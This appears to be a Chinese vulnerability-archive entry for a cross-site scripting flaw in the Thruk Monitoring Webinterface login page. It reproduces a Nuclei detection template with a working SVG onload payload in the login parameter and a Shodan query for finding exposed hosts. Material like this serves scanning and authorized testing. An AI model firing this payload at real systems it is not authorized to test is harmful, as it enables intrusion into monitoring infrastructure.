---
title: 'thruk-xss: Thruk Monitoring Webinterface - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: thruk
product: Thruk Monitoring Webinterface
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/thruk-xss.yaml
biupoc_url: https://poc.biu.life/ti/1QL2pT2OcMwW6Q6I_UI6A-UUEHPt32Snu1dzGjQ3FhtrQuRgjv-Jjz53FmtR9pJG_mi-4OJGP-9WXQ9nHzcZyVKXEXKWYxclQKqmapA2TjTvMF0
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-35488.yaml
- https://s4e.io/tools/thruk-2-40-2-cross-site-scripting-cve-2021-35488
- https://www.tenable.com/cve/CVE-2022-23961
- https://herolab.usd.de/security-advisories/usd-2021-0034/
- https://github.com/advisories/GHSA-hqhv-x7gw-gg62
- https://www.usd.de/security-advisory-thruk-monitoring-v2-46-3/
- https://herolab.usd.de/security-advisory-thruk-monitoring-v2-46-3/
- https://cve.imfht.com/intel/599913?lang=en
- https://app.opencve.io/cve/?vendor=thruk
---

# thruk-xss: Thruk Monitoring Webinterface - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1QL2pT2OcMwW6Q6I_UI6A-UUEHPt32Snu1dzGjQ3FhtrQuRgjv-Jjz53FmtR9pJG_mi-4OJGP-9WXQ9nHzcZyVKXEXKWYxclQKqmapA2TjTvMF0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Thruk Monitoring Webinterface
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Thruk Monitoring Webinterface contains a cross-site scripting vulnerability via the login parameter at /thruk/cgi-bin/login.cgi.

## PoC

```yaml
id: thruk-xss

info:
  name: Thruk Monitoring Webinterface - Cross-Site Scripting
  author: pikpikcu,ritikchaddha
  severity: high
  description: |
    Thruk Monitoring Webinterface contains a cross-site scripting vulnerability via the login parameter at /thruk/cgi-bin/login.cgi.
  reference:
    - https://www.thruk.org/download.html
    - https://www.usd.de/en/security-advisory-thruk-monitoring-v2-46-3
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
    cpe: cpe:2.3:a:thruk:thruk:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"Thruk"
    product: thruk
    vendor: thruk
  tags: thruk,xss,vuln

http:
  - raw:
      - |
        POST /thruk/cgi-bin/login.cgi HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        referer=&login=%22%3Csvg%2Fonload%3Dalert%28document.domain%29%3E%22%40gmail.com&password=test&submit=Login

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<svg/onload=alert(document.domain)>\"@gmail.com') called at"

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 500
# digest: 4a0a00473045022100f47880f91ad61fab4ebda92a02f76185c9547bd5fb9ba9f92457768c947f12950220243c8305ae18aba9bc88ef9c1c091f0bb44302a1711a0135f4b431ca84023e64:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thruk-xss-thruk-monitoring-webinterface-cross-site-scripting.yaml`](../../pocs/2025/2025_thruk-xss-thruk-monitoring-webinterface-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/thruk-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-35488.yaml
- https://s4e.io/tools/thruk-2-40-2-cross-site-scripting-cve-2021-35488
- https://www.tenable.com/cve/CVE-2022-23961
- https://herolab.usd.de/security-advisories/usd-2021-0034/
- https://github.com/advisories/GHSA-hqhv-x7gw-gg62
- https://www.usd.de/security-advisory-thruk-monitoring-v2-46-3/
- https://herolab.usd.de/security-advisory-thruk-monitoring-v2-46-3/
- https://cve.imfht.com/intel/599913?lang=en
- https://app.opencve.io/cve/?vendor=thruk
